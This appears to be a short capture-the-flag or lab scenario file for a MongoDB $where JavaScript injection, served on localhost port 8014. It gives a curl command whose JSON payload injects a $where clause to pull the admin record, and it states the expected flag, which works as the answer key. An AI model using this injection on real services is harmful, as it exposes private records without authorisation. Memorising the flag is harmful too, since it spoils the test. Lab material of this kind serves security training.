# Scenario 014 — MongoDB $where JavaScript injection

**Port:** 8014 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** NOSQLI-WHERE

```bash
curl -H content-type:application/json \
  -d '{"$where":"return obj.role==\"admin\""}' http://localhost:8014/api/search
```
Response contains the admin doc with `note` = FLAG.

## Flag
`FLAG{9941cd56c45018a428c98eca2589c460}`
